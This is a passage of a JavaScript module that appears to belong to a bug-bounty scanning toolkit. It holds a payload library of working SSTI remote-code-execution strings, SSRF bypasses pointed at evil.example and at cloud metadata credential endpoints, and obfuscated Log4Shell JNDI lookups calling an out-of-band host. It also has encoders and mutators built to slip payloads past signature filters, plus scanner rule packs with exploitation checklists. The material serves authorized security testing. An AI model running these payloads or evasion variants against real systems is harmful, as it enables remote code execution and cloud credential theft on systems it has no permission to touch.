  P('ssti', 'jinja', "{{request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('eval')('__import__(\\'os\\').popen(\\'id\\').read()')}}", 'attr() chain avoids dot and bracket filters', ['bypass']),
  P('ssti', 'jinja', '{%print(7*7)%}', 'print tag when output is suppressed'),
  P('ssti', 'twig', '{{[0]|reduce("system","id")}}', 'Twig 1.x reduce gadget', ['gadget']),
  P('ssti', 'freemarker', '<#assign value="freemarker.template.utility.Execute"?new()>${value("id")}', 'Freemarker Execute, the classic RCE'),
  P('ssti', 'freemarker', '${7*7?c}', 'numeric format probe that survives string coercion'),
  P('ssti', 'erb', '<%= `id` %>', 'backtick execution in ERB'),
  P('ssti', 'generic', '{{7*7}}${7*7}<%= 7*7 %>#{7*7}', 'combined probe: one request identifies the engine'),

  /* --------------------------------------------------------- SSRF: 2026 shapes */
  P('ssrf', 'bypass', 'http://127.0.0.1:80@evil.example/', 'userinfo where the host is evil, not loopback'),
  P('ssrf', 'bypass', 'http://127.0.0.1%00.evil.example/', 'null byte truncates the host check'),
  P('ssrf', 'bypass', 'http://[0:0:0:0:0:ffff:127.0.0.1]/', 'full-form IPv4-mapped IPv6'),
  P('ssrf', 'bypass', 'http://①②⑦.⓪.⓪.①/', 'circled digits normalise to 127.0.0.1 in some parsers', ['bypass']),
  P('ssrf', 'bypass', 'http://127.0.0.1:6379/', 'redis without auth - INFO returns in the body'),
  P('ssrf', 'bypass', 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'IMDS role name, then read the credentials'),
  P('ssrf', 'metadata', 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token', 'GCP service-account token'),
  P('ssrf', 'metadata', 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/', 'Azure managed identity token'),

  /* ------------------------------------------------- jndi / log4shell shapes */
  P('jndi', 'ldap', '${jndi:ldap://COLLABORATOR/a}', 'Log4Shell baseline - check every header, not just the body', ['baseline']),
  P('jndi', 'ldap', '${${lower:j}ndi:${lower:l}dap://COLLABORATOR/a}', 'lower() obfuscation, matches most signature sets'),
  P('jndi', 'ldap', '${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://COLLABORATOR/a}', 'empty-default obfuscation', ['bypass']),
  P('jndi', 'ldap', '${jndi:${lower:l}${lower:d}${lower:a}${lower:p}://COLLABORATOR/a}', 'per-character lower()'),
  P('jndi', 'ldap', '${jndi:rmi://COLLABORATOR/a}', 'RMI instead of LDAP when LDAP is egress-blocked'),
  P('jndi', 'ldap', '${${env:ENV_NAME:-j}ndi:ldap://COLLABORATOR/a}', 'env-var default obfuscation', ['bypass']),
];

/* ========================================================================== *
 * Synthesis: deterministic encoding variants
 * ========================================================================== */

const ENCODERS = {
  raw: { label: 'raw', fn: (s) => s },
  url: { label: 'url', fn: (s) => encodeURIComponent(s) },
  url_all: {
    label: 'url-all',
    fn: (s) => [...s].map((c) => '%' + c.charCodeAt(0).toString(16).padStart(2, '0')).join(''),
  },
  double_url: { label: 'double-url', fn: (s) => encodeURIComponent(encodeURIComponent(s)) },
  html_entity: {
    label: 'html-entity',
    fn: (s) => [...s].map((c) => (/[<>&"'/]/.test(c) ? `&#${c.charCodeAt(0)};` : c)).join(''),
  },
  html_hex: {
    label: 'html-hex',
    fn: (s) => [...s].map((c) => (/[<>&"'/]/.test(c) ? `&#x${c.charCodeAt(0).toString(16)};` : c)).join(''),
  },
  unicode: {
    label: 'unicode',
    fn: (s) => [...s].map((c) => (/[<>&"'/]/.test(c) ? `\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}` : c)).join(''),
  },
  js_hex: {
    label: 'js-hex',
    fn: (s) => [...s].map((c) => (/[<>&"'/]/.test(c) ? `\\x${c.charCodeAt(0).toString(16).padStart(2, '0')}` : c)).join(''),
  },
  case_swap: {
    label: 'case-swap',
    fn: (s) => [...s].map((c, i) => (i % 2 ? c.toUpperCase() : c.toLowerCase())).join(''),
  },
};

/* Mutations that break a naive pattern match without changing the payload's
   meaning in a browser or parser. Each returns null when it does not apply. */
const MUTATORS = [
  {
    id: 'comment-split',
    label: 'comment-split',
    families: ['xss', 'sqli'],
    fn: (s) => {
      if (/<script/i.test(s)) return s.replace('<script', '<scr<!-- -->ipt');
      if (/\balert\(/.test(s)) return s.replace('alert(', 'al<!-- -->ert(');
      if (/\bUNION\b/i.test(s)) return s.replace(/UNION/i, 'UN/**/ION');
      if (/\bSELECT\b/i.test(s)) return s.replace(/SELECT/i, 'SEL/**/ECT');
      return null;
    },
  },
  {
    id: 'null-byte',
    label: 'null-byte',
    families: ['lfi', 'open_redirect'],
    fn: (s) => (s.includes('.') ? `${s}%00` : null),
  },
  {
    id: 'whitespace',
    label: 'whitespace',
    families: ['cmdi', 'sqli', 'xss'],
    fn: (s) => (/ /.test(s) ? s.replace(/ /g, '/**/') : null),
  },
  {
    id: 'semicolon',
    label: 'semicolon',
    families: ['xss', 'ssti'],
    fn: (s) => (s.includes('<') ? s.replace(/>/g, '/>') : null),
  },
];

function families() {
  return FAMILIES.map((f) => ({
    ...f,
    count: PAYLOADS.filter((p) => p.family === f.id).length,
  }));
}

function familyById(id) {
  return FAMILIES.find((f) => f.id === String(id || '').toLowerCase()) || null;
}

function search({ family, context, q, tag, limit = 500 } = {}) {
  const needle = String(q || '').trim().toLowerCase();
  const fam = family ? String(family).toLowerCase() : null;
  const ctx = context ? String(context).toLowerCase() : null;
  const t = tag ? String(tag).toLowerCase() : null;

  let rows = PAYLOADS;
  if (fam) rows = rows.filter((p) => p.family === fam);
  if (ctx) rows = rows.filter((p) => p.context === ctx);
  if (t) rows = rows.filter((p) => p.tags.includes(t));
  if (needle) {
    rows = rows.filter((p) =>
      [p.payload, p.note, p.context, p.family].join(' ').toLowerCase().includes(needle)
    );
  }
  return rows.slice(0, Math.min(Number(limit) || 500, 2000));
}

/**
 * Derive encoded variants for one family (or one seed). The output is stable
 * for the same inputs, so a test matrix saved today reads the same tomorrow.
 *
 * @param {object} req
 * @param {string} req.family    family id, required unless payload is given
 * @param {string} [req.context] narrow to one context
 * @param {string} [req.payload] synthesise around one seed instead of the family
 * @param {string[]} [req.encodings] subset of ENCODERS keys
 * @param {number} [req.limit=60] maximum rows returned
 */
function synthesize({ family, context, payload, encodings, limit = 60 } = {}) {
  const fam = family ? familyById(family) : null;
  if (family && !fam) {
    const err = new Error(`unknown family: ${family}`);
    err.code = 'UNKNOWN_FAMILY';
    throw err;
  }

  let seeds;
  if (payload) {
    seeds = [{ family: family || 'custom', context: context || 'custom', payload: String(payload), note: 'operator supplied', tags: [] }];
  } else {
    seeds = search({ family, context });
  }

  const keys = Array.isArray(encodings) && encodings.length
    ? encodings.filter((k) => Object.prototype.hasOwnProperty.call(ENCODERS, k))
    : ['raw', 'url', 'html_entity', 'unicode', 'case_swap'];
  if (!keys.length) keys.push('raw');

  const out = [];
  const seen = new Set();

  const push = (p, variant, transform, note) => {
    const key = `${variant}\u0000${transform}`;
    if (seen.has(key)) return;
    seen.add(key);
    out.push({
      family: p.family,
      context: p.context,
      variant,
      transform,
      note: note || p.note,
    });
  };

  for (const seed of seeds) {
    for (const key of keys) {
      const enc = ENCODERS[key];
      const variant = enc.fn(seed.payload);
      if (variant !== seed.payload) push(seed, variant, enc.label);
    }
    for (const mut of MUTATORS) {
      if (fam && !mut.families.includes(fam.id) && !mut.families.includes(seed.family)) continue;
      const variant = mut.fn(seed.payload);
      if (variant) push(seed, variant, mut.label, `${seed.note} · ${mut.label}`);
    }
  }

  return {
    family: fam ? fam.id : family || 'custom',
    count: out.length,
    rows: out.slice(0, Math.min(Math.max(Number(limit) || 60, 1), 400)),
    note: 'Variants are detection material. Confirm the sink, then report the impact — not the string.',
  };
}

/* ========================================================================== *
 * Rule packs
 * ========================================================================== */

/**
 * A pack is one hunting intent. `scan` feeds the orchestrator form; `nuclei`
 * is translated into -severity/-tags/-etags; `manual` is the checklist that
 * decides whether a scanner hit becomes a report.
 */
const RULE_PACKS = [
  {
    id: 'quick',
    label: 'Quick pass',
    intent: 'First contact with a new scope: live hosts, exposed admin surfaces, obvious criticals.',
    severity: 'critical,high',
    tags: 'cve,exposure,misconfig,default-login,takeover',
    excludeTags: 'intrusive,dos,fuzz',
    scan: { maxEndpoints: 40, timeoutMinutes: 20, depth: 2, rateLimit: 150 },
    skip: [],
    manual: [
      'Read the program brief twice: excluded assets, rate limits, and what counts as duplicate',
      'Open every live host in a browser before scanning it — screenshots beat banners',
      'Check /robots.txt, /sitemap.xml and /.well-known/security.txt on each root',
      'Look for staging., dev., uat., test. and *.internal in the subdomain list',
    ],
  },
  {
    id: 'jvm-deser',
    label: 'JVM / deserialization',
    intent: 'The two families behind most 2024-2026 critical RCEs: JNDI lookups that walk out through a log line, and deserialization sinks that accept a type from the request.',
    severity: 'critical,high',
    tags: 'cve,rce,jndi,log4j,deserialization,java,spring,struts,weblogic,jenkins',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 80, timeoutMinutes: 30, depth: 2, rateLimit: 100 },
    skip: [],
    manual: [
      'Point every header and every reflected field at your own LDAP/DNS listener — JNDI fires from the log call, not the parser',
      'A callback proves the lookup; it does not prove execution. Escalate the LDAP response to a serialized gadget and watch for the second connection',
      'For deserialization, a stack trace naming ObjectInputStream / BinaryFormatter / unserialize is the real signal — a 500 alone is not',
      'Java version gates the chain: JDK 8u191+ blocks remote codebase, so a modern target needs a local-gadget chain instead',
      'Check ViewerState / ViewState MAC settings on anything ASP.NET before spending time on a gadget chain',
    ],
    families: ['jndi', 'deser'],
  },
  {
    id: 'standard',
    label: 'Standard sweep',
    intent: 'The default engagement profile: all high-signal tags, a wider endpoint budget.',
    severity: 'critical,high',
    tags: 'cve,exposure,misconfig,default-login,takeover,tech,cms,panel',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 100, timeoutMinutes: 45, depth: 2, rateLimit: 150 },
    skip: [],
    manual: [
      'Fingerprint every host before trusting a template hit — version banners lie',
      'Confirm a CVE with a version check plus the vendor advisory, not the template name',
      'Re-run any hit from a different source IP to rule out a WAF custom page',
    ],
  },
  {
    id: 'deep',
    label: 'Deep sweep',
    intent: 'Long engagement, medium included, more endpoints — schedule it and walk away.',
    severity: 'critical,high,medium',
    tags: 'cve,exposure,misconfig,default-login,takeover,tech,cms,panel,wordpress,joomla,drupal',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 150, timeoutMinutes: 60, depth: 3, rateLimit: 120 },
    skip: [],
    manual: [
      'Budget in requests, not minutes: templates × endpoints × 2.5 at the observed rps',
      'Stop the scan if the WAF error ratio passes ~10% — the results are noise at that point',
    ],
  },
  {
    id: 'takeover',
    label: 'Subdomain takeover',
    intent: 'Dangling CNAMEs and unclaimed buckets/services across the whole subdomain list.',
    severity: 'high,critical',
    tags: 'takeover,dns,cloud',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 60, timeoutMinutes: 25, depth: 1, rateLimit: 100 },
    skip: ['katana'],
    manual: [
      'Resolve every host; a CNAME to an unclaimed S3/Heroku/GitHub Pages target is the finding',
      'Confirm by claiming the resource on a throwaway account — never leave it claimed',
      'Check NS delegation too: a dangling NS is a full-domain takeover',
      'Report with the exact CNAME chain and a screenshot of the unclaimed provider page',
    ],
  },
  {
    id: 'secrets',
    label: 'Secrets & JS analysis',
    intent: 'Find keys in bundles, source maps and public repos before someone else does.',
    severity: 'high,critical,medium',
    tags: 'exposure,js,config,backup,debug',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 120, timeoutMinutes: 30, depth: 3, rateLimit: 120 },
    skip: [],
    manual: [
      'Pull every .js and .map file; grep for aws_, AIza, sk_live, xox[baprs]-, gh[pous]_',
      'Check source maps for original paths — they name internal services',
      'Verify a key with a read-only call before reporting; a dead key is not a finding',
      'Check the same key against GitHub search — it may already be public and out of scope',
    ],
  },
  {
    id: 'misconfig',
    label: 'Misconfiguration & exposure',
    intent: 'Debug endpoints, directory listing, backup files, exposed panels, default creds.',
    severity: 'high,medium,critical',
    tags: 'exposure,misconfig,debug,backup,config,panel,default-login',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 100, timeoutMinutes: 30, depth: 2, rateLimit: 150 },
    skip: [],
    manual: [
      'Try the boring paths: /.git/HEAD, /.env, /backup.zip, /server-status, /actuator/env',
      'A default login is only a finding if you can change state with it — prove one write',
      'Check for directory listing on upload and asset directories',
      'Verify .git exposure with a real object read, not just a 200 on /.git/',
    ],
  },
  {
    id: 'cves',
    label: 'Known CVE sweep',
    intent: 'Version-matched CVEs on whatever the fingerprint says is running.',
    severity: 'critical,high',
    tags: 'cve',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 80, timeoutMinutes: 40, depth: 2, rateLimit: 150 },
    skip: [],
    manual: [
      'Banner → exact version → vendor advisory → exploitability. Skip any step and you file a false positive',
      'A patched-looking version can still be vulnerable behind a backport; check the changelog',
      'Do not run destructive PoCs on production — prove with a read-only request or a timing oracle',
    ],
  },
  {
    id: 'api',
    label: 'API surface',
    intent: 'GraphQL, OpenAPI docs, version drift and broken object-level authorisation.',
    severity: 'high,critical,medium',
    tags: 'api,graphql,swagger,exposure,misconfig',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 120, timeoutMinutes: 35, depth: 3, rateLimit: 120 },
    skip: [],
    manual: [
      'Hunt for /swagger.json, /openapi.json, /v3/api-docs, /graphql — schema first, fuzz later',
      'Create two accounts and swap object ids: IDOR is still the highest-yield bug class',
      'Test old API versions: /v1 where the UI uses /v2',
      'Check whether the gateway enforces auth that the service itself does not',
    ],
  },
  {
    id: 'cloud',
    label: 'Cloud & storage',
    intent: 'S3/GCS/Azure blobs, metadata reachability, and public buckets named after the target.',
    severity: 'critical,high',
    tags: 'cloud,s3,azure,gcp,exposure,misconfig',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 60, timeoutMinutes: 25, depth: 1, rateLimit: 100 },
    skip: ['katana'],
    manual: [
      'Enumerate bucket names from JS, DNS and certificate SANs, then test list permission only',
      'A public bucket is a finding only if it holds data the program considers sensitive',
      'Check for SSRF-reachable metadata endpoints on every URL-fetching feature',
      'Redact any credential you recover before it touches a report or a screenshot',
    ],
  },
  {
    id: 'xss',
    label: 'XSS & client-side',
    intent: 'Reflection hunting with the payload forge open in the next tab.',
    severity: 'high,medium',
    tags: 'xss,dom,injection',
    excludeTags: 'intrusive,dos,fuzz',
    scan: { maxEndpoints: 150, timeoutMinutes: 30, depth: 3, rateLimit: 120 },
    skip: [],
    manual: [
      'Find the sink before the payload: innerHTML, document.write, eval, href assignment',
      'Check the CSP — a missing script-src makes reflected XSS trivially exploitable',
      'Test stored paths: profile names, comments, file names, support tickets',
      'A self-XSS that needs the victim to paste code is not a valid report on most programs',
    ],
  },
  {
    id: 'ssrf',
    label: 'SSRF & fetch features',
    intent: 'Every feature that takes a URL, aimed at your own listener first.',
    severity: 'high,critical',
    tags: 'ssrf,oast,exposure',
    excludeTags: 'intrusive,dos',
    scan: { maxEndpoints: 100, timeoutMinutes: 30, depth: 2, rateLimit: 100 },
    skip: [],
    manual: [
      'Start with a collaborator URL — a callback proves the server fetched it',
      'Then test loopback, then metadata, then scheme smuggling, in that order',
      'Check redirect-following: an allowed host that 302s to 169.254.169.254 is the bug',
      'DNS rebinding beats an allow-list that resolves once at validation time',
    ],
  },
];

function packs() {
  return RULE_PACKS.map((p) => ({ ...p, manualCount: p.manual.length }));
}

function packById(id) {
  return RULE_PACKS.find((p) => p.id === String(id || '').toLowerCase()) || null;
}

/** Translate a pack into the option object POST /api/scan/start accepts. */
function packToScanOptions(id) {
  const pack = packById(id);
  if (!pack) {
    const err = new Error(`unknown rule pack: ${id}`);
    err.code = 'UNKNOWN_PACK';
    throw err;
  }
  return {
    pack: pack.id,
    severity: pack.severity,
    includeTags: pack.tags,
    excludeTags: pack.excludeTags,
    maxEndpoints: pack.scan.maxEndpoints,
    timeoutMinutes: pack.scan.timeoutMinutes,
    katanaDepth: pack.scan.depth,
    rateLimit: pack.scan.rateLimit,
    skipStages: pack.skip,
    manual: pack.manual,
  };
}

/**
 * Merge several packs into one option set (the checklist in the Agent page).
 *
 * The rules are deliberately conservative:
 *   severity / tags   union      - never lose a detection the operator ticked
 *   budget            max        - the widest single requirement wins
 *   rateLimit         min        - the slowest pack sets the pace
 *   skipStages        intersection - a stage is only skipped if every pack skips it
 *   manual            union      - deduplicated checklist
 */
function mergePacks(ids) {
  const list = [...new Set((Array.isArray(ids) ? ids : []).map((id) => String(id || '').toLowerCase()))].filter(Boolean);
  if (!list.length) {
    const err = new Error('no packs selected');
    err.code = 'EMPTY_SELECTION';
    throw err;
  }
  const chosen = list.map((id) => {
    const pack = packById(id);
    if (!pack) {
      const err = new Error(`unknown rule pack: ${id}`);
      err.code = 'UNKNOWN_PACK';
      throw err;
    }
    return pack;
  });

  const severities = [];
  const include = [];
  const exclude = [];
  const manual = [];
  const seenRule = new Set();

  for (const pack of chosen) {
    for (const s of pack.severity.split(',')) {
      const value = s.trim().toLowerCase();
      if (value && !severities.includes(value)) severities.push(value);
    }
    for (const tag of pack.tags.split(',')) {
      const value = tag.trim();
      if (value && !include.includes(value)) include.push(value);
    }
    for (const tag of pack.excludeTags.split(',')) {
      const value = tag.trim();
      if (value && !exclude.includes(value)) exclude.push(value);
    }
    for (const rule of pack.manual) {
      if (seenRule.has(rule)) continue;
      seenRule.add(rule);
      manual.push(rule);
    }
  }

  const skip = chosen
    .map((pack) => new Set(pack.skip))
    .reduce((acc, set) => acc.filter((stage) => set.has(stage)), [...new Set(chosen[0].skip)]);

  /* The scan validator accepts a tag string up to 8000 characters; a wide
     selection would otherwise be truncated at the 200-char boundary that made
     the full 80-tag vocabulary look like a syntax error. Drop whole tags. */
  const capTags = (list) => {
    const kept = [...list];
    while (kept.length && kept.join(',').length > 8000) kept.pop();
    return kept.join(',');
  };

  return {
    packs: chosen.map((p) => p.id),
    options: {
      severity: severities.join(','),
      includeTags: capTags(include),
      excludeTags: capTags(exclude),
      maxEndpoints: Math.max(...chosen.map((p) => p.scan.maxEndpoints)),
      timeoutMinutes: Math.max(...chosen.map((p) => p.scan.timeoutMinutes)),
      katanaDepth: Math.max(...chosen.map((p) => p.scan.depth)),
      rateLimit: Math.min(...chosen.map((p) => p.scan.rateLimit)),
      skipStages: skip,
    },
    manual,
  };
}

module.exports = {
  families,
  familyById,
  search,
  synthesize,
  packs,
  packById,
  packToScanOptions,
  mergePacks,
  counts: () => ({
    families: FAMILIES.length,
    payloads: PAYLOADS.length,
    packs: RULE_PACKS.length,
    rules: RULE_PACKS.reduce((n, p) => n + p.manual.length, 0),
  }),
};